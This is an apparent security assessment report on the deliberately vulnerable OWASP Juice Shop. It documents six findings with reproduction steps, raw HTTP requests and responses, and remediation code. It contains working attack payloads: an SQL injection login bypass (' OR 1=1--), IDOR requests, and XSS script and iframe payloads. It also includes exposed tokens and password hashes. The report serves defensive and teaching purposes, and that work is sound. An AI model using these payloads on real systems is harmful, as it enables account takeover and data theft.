# Application Security Assessment Report

**Engagement ID:** APPSEC-2026-001  
**Target Application:** OWASP Juice Shop (`https://demo.owasp-juice.shop`)  
**Assessment Type:** Gray-Box Manual Web & REST API Security Review  
**Date of Testing:** December 15, 2026  
**Assessor:** Puchala Pratheek Reddy  

---

## 1. Executive Summary & Scope

### 1.1 Scope & Testing Boundaries
Testing was conducted exclusively against the authorized OWASP Juice Shop sandbox environment (`demo.owasp-juice.shop`). Manual testing focused on API and browser-level security controls without automated denial-of-service or high-volume brute-force traffic:
* **In-Scope:** Authentication endpoints (`/rest/user/login`), basket/resource APIs (`/rest/basket/{id}`), user directory APIs (`/api/users`), product review mutations (`/rest/products/{id}/reviews`), and client-side routing/search sinks (`/#/search`).
* **Out-of-Scope:** Hosting provider infrastructure (Heroku), denial-of-service testing, and social engineering.

### 1.2 Risk Distribution
* **Critical:** 1
* **High:** 4
* **Medium:** 1
* **Low / Informational:** 0

---

## 2. Detailed Technical Findings

---

### [APPSEC-01] SQL Injection Authentication Bypass

* **Severity:** Critical (`CVSS v3.1: 9.8` — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)
* **Category:** OWASP A03:2021 – Injection / CWE-89
* **Affected Endpoint:** `POST /rest/user/login`
* **Status:** Open

#### Description
The `email` field in the JSON authentication payload is concatenated directly into a raw SQLite query without parameterization. Submitting a boolean tautology payload (`' OR 1=1--`) alters the query logic to evaluate as true for the first record in the `Users` table, authenticating the attacker as the primary administrator (`admin@juice-sh.op`) without valid credentials.

#### Steps to Reproduce
1. Intercept `POST /rest/user/login` in Burp Suite Proxy and send the request to **Repeater**.
2. Set the JSON request body `email` value to `' OR 1=1--` with any arbitrary `password`.
3. Forward the request and observe the `200 OK` response containing a valid administrative JWT (`bid: 1`, `umail: "admin@juice-sh.op"`).

#### Proof of Concept (HTTP Request & Response)
```http
POST /rest/user/login HTTP/2
Host: demo.owasp-juice.shop
Content-Type: application/json
Accept: application/json, text/plain, */*

{"email":"' OR 1=1--","password":"22"}
```

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8

{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9...","bid":1,"umail":"admin@juice-sh.op"}}
```

*(Supporting Evidence: `screenshots/finding-01-sqli-login.png`)*

#### Business Impact

Complete unauthenticated compromise of the highest-privileged administrative account, enabling unauthorized access to customer records, administrative panels, and application data integrity.

#### Remediation

Use parameterized queries or safe ORM bindings so user input is treated strictly as data rather than executable SQL syntax:

```javascript
// Secure Sequelize parameterized query
const user = await models.User.findOne({
  where: {
    email: req.body.email,
    deletedAt: null
  }
});
```

---

### [APPSEC-02] Broken Object Level Authorization (IDOR) on User Baskets

* **Severity:** High (`CVSS v3.1: 7.5` — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`)
* **Category:** OWASP API1:2023 – Broken Object Level Authorization / CWE-639
* **Affected Endpoint:** `GET /rest/basket/{id}`
* **Status:** Open

#### Description

The `/rest/basket/{id}` endpoint relies on a predictable sequential integer identifier (`id`) and fails to verify whether the authenticated caller owns the requested basket resource. Modifying the path identifier from `/rest/basket/1` to `/rest/basket/3` returns another user's private shopping basket contents.

#### Steps to Reproduce

1. Authenticate as User ID `1` and capture a legitimate `GET /rest/basket/1` request in Burp Suite.
2. Send the request to **Repeater** and change the URL path to `GET /rest/basket/3`.
3. Submit the request and observe `200 OK` returning `"UserId": 3` and associated basket items.

#### Proof of Concept (HTTP Request & Response)

```http
GET /rest/basket/3 HTTP/2
Host: demo.owasp-juice.shop
Authorization: Bearer <USER_1_JWT_TOKEN>
Accept: application/json, text/plain, */*
```

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8

{"status":"success","data":{"id":3,"coupon":null,"UserId":3,"Products":[{"id":4,"name":"Raspberry Juice (1000ml)","price":4.99,"BasketItem":{"ProductId":4,"BasketId":3,"id":5,"quantity":1}}]}}
```

*(Supporting Evidence: `screenshots/finding-03-idor-basket.png`)*

#### Business Impact

Any authenticated user can enumerate sequential basket IDs (`1..N`) to harvest customer shopping habits, applied coupon codes, and order intent across the entire user base.

#### Remediation

1. Derive the user's identity strictly from the verified server-side JWT/session context (`req.user.id`) rather than trusting a user-supplied URL parameter, or enforce explicit ownership validation before returning data:

```javascript
if (basket.UserId !== req.user.id) {
  return res.status(403).json({ error: 'Access denied: resource ownership mismatch' });
}
```

2. Replace sequential integer IDs with non-enumerable UUIDv4 identifiers.

---

### [APPSEC-03] Excessive User Data & Privilege Token Exposure

* **Severity:** High (`CVSS v3.1: 7.5` — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`)
* **Category:** OWASP API3:2023 – Broken Object Property Level Authorization / CWE-213
* **Affected Endpoint:** `GET /api/users`
* **Status:** Open

#### Description

The `/api/users` REST endpoint serializes and returns complete internal user model records (76 accounts observed during testing), including email addresses, assigned privilege roles (`admin`, `accounting`, `deluxe`, `customer`), `lastLoginIp` metadata, and non-empty `deluxeToken` bearer values.

#### Steps to Reproduce

1. Send a `GET /api/users` request in Burp Repeater with an active session token.
2. Inspect the JSON array in the `200 OK` response body.
3. Observe full enumeration of all user IDs (`1` through `76`), administrative emails, and active `deluxeToken` strings.

#### Proof of Concept (HTTP Request & Response)

```http
GET /api/users HTTP/2
Host: demo.owasp-juice.shop
Authorization: Bearer <JWT_TOKEN>
Accept: application/json, text/plain, */*
```

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8

{"status":"success","data":[{"id":1,"email":"admin@juice-sh.op","role":"admin","isActive":true},{"id":5,"email":"ciso@juice-sh.op","role":"deluxe","deluxeToken":"d715c2c75d4a42d3825a050e0a0163c1959b51165373f17bd8eed7b1e05bf20d"}]}
```

*(Supporting Evidence: `screenshots/finding-05-user-exposure.png`)*

#### Business Impact

Exposes PII (emails, IP addresses), internal role mappings for targeted spear-phishing/privilege escalation, and reusable membership tokens (`deluxeToken`).

#### Remediation

1. Enforce strict Role-Based Access Control (RBAC) restricting `/api/users` directory listing exclusively to authorized administrative roles.
2. Implement explicit Data Transfer Objects (DTOs) / field allowlisting on API responses so sensitive attributes (`deluxeToken`, `lastLoginIp`, internal flags) are never serialized to clients.

---

### [APPSEC-04] DOM-Based Cross-Site Scripting (XSS) & Unsanitized API Storage

* **Severity:** High (`CVSS v3.1: 7.1` — `AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`)
* **Category:** OWASP A03:2021 – Injection / CWE-79
* **Affected Endpoints:** `/#/search?q=` (Client DOM) & `PUT /rest/products/{id}/reviews` (Server API)
* **Status:** Open

#### Description

Two related input-handling weaknesses were identified:

1. **DOM-Based XSS:** The Angular frontend reads the `q` search query parameter and bypasses Angular's built-in DOM sanitization (`bypassSecurityTrustHtml`), executing arbitrary JavaScript payloads such as ``<iframe src="javascript:alert(`xss`)">`` in the victim's browser context.
2. **Lack of Server-Side Input Sanitization:** Submitting raw `<script>alert(document.domain)</script>` payloads to `PUT /rest/products/3/reviews` succeeds with `201 Created`, persisting unsanitized HTML directly into the backend database.

#### Steps to Reproduce

1. Navigate to ``/#/search?q=<iframe src="javascript:alert(`xss`)">`` in the browser to trigger client-side script execution.
2. Additionally, intercept `PUT /rest/products/3/reviews` in Burp Repeater and submit raw HTML tags in the `message` JSON field; observe `201 Created` without server-side validation or encoding.

#### Proof of Concept (HTTP Request & Response)

```http
PUT /rest/products/3/reviews HTTP/2
Host: demo.owasp-juice.shop
Authorization: Bearer <JWT_TOKEN>
Content-Type: application/json

{
  "message": "<script>alert(document.domain)</script>",
  "author": "admin@juice-sh.op"
}
```

```http
HTTP/2 201 Created
Content-Type: application/json; charset=utf-8

{"status":"success"}
```

*(Supporting Evidence: `screenshots/finding-04-dom-xss.png` and `screenshots/finding-04-review-xss.png`)*

#### Business Impact

An attacker can craft malicious search links to execute arbitrary JavaScript in an authenticated user's session, enabling session token theft from `localStorage`/cookies, unauthorized actions, or phishing overlays.

#### Remediation

1. Remove all calls to `DomSanitizer.bypassSecurityTrustHtml()` on untrusted user input and rely on Angular's default contextual escaping.
2. Sanitize or reject HTML markup server-side on `PUT /rest/products/{id}/reviews` using an allowlist sanitizer (e.g., `DOMPurify` / `sanitize-html`).
3. Deploy a strict `Content-Security-Policy` (CSP) header disallowing inline script execution (`script-src 'self'`).

---

### [APPSEC-05] Weak Password Hashing (Unsalted MD5) & Password Hash Embedded in JWT

* **Severity:** High (`CVSS v3.1: 7.4` — `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N`)
* **Category:** OWASP A02:2021 – Cryptographic Failures / CWE-328 & CWE-200
* **Affected Endpoint:** `POST /rest/user/login`
* **Status:** Open

#### Description

Inspection of authentication responses revealed two cryptographic design flaws:

1. Passwords are hashed using **unsalted MD5** (evidenced by password `"22"` hashing to `b6d767d2f8ed5d21a44b0e5886680cb9` and admin password hashing to `0192023a7bbd73250516f069df18b500`).
2. The issued JWT token embeds the user's entire database object—including the `"password"` MD5 hash—inside its Base64URL-encoded payload.

#### Proof of Concept (Decoded JWT Payload)

```json
{
  "data": {
    "id": 1,
    "email": "admin@juice-sh.op",
    "password": "0192023a7bbd73250516f069df18b500",
    "role": "admin"
  },
  "bid": 1,
  "iat": 1797312375
}
```

*(Supporting Evidence: `screenshots/finding-01-sqli-login.png` and `screenshots/finding-02-error-disclosure.png`)*

#### Business Impact

Any party who inspects a JWT (via XSS, logs, or proxy caches) obtains the user's unsalted MD5 password hash, which can be cracked offline in milliseconds using standard rainbow tables.

#### Remediation

1. Migrate password hashing to **Argon2id** or **bcrypt** (minimum work factor 12) with unique per-user cryptographic salts.
2. Minimize JWT claims to contain only non-sensitive identifiers (`sub` user ID, `role`, `iat`, `exp`) and never include password hashes or internal secrets.

---

### [APPSEC-06] Verbose SQLite Stack Trace & Query Disclosure

* **Severity:** Medium (`CVSS v3.1: 5.3` — `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`)
* **Category:** OWASP A05:2021 – Security Misconfiguration / CWE-209
* **Affected Endpoint:** `POST /rest/user/login`
* **Status:** Open

#### Description

Submitting an unescaped single quote (`'`) in the `email` field triggers an unhandled `SequelizeDatabaseError` (`500 Internal Server Error`) that returns the full Node.js stack trace, internal filesystem paths (`/app/node_modules/sequelize/lib/dialects/sqlite/query.js`), database dialect (`SQLITE_ERROR`), and exact raw SQL query structure.

#### Proof of Concept (HTTP Request & Response)

```http
POST /rest/user/login HTTP/2
Host: demo.owasp-juice.shop
Content-Type: application/json

{"email":"'","password":"22"}
```

```http
HTTP/2 500 Internal Server Error
Content-Type: application/json; charset=utf-8

{
  "error": {
    "message": "SQLITE_ERROR: near \"b6d767d2f8ed5d21a44b0e5886680cb9\": syntax error",
    "stack": "Error\n    at Database.<anonymous> (/app/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27)...",
    "sql": "SELECT * FROM Users WHERE email = ''' AND password = 'b6d767d2f8ed5d21a44b0e5886680cb9' AND deletedAt IS NULL"
  }
}
```

*(Supporting Evidence: `screenshots/finding-02-error-disclosure.png`)*

#### Business Impact

Provides attackers with internal server directory layouts, ORM versions, database dialect details, and exact query syntax to craft targeted injection exploits.

#### Remediation

Configure a global Express error-handling middleware in production (`NODE_ENV=production`) that logs full stack traces server-side while returning only a generic error response and correlation ID to the client:

```javascript
app.use((err, req, res, next) => {
  console.error({ requestId: req.id, stack: err.stack });
  res.status(500).json({ error: 'An unexpected internal error occurred.', requestId: req.id });
});
```
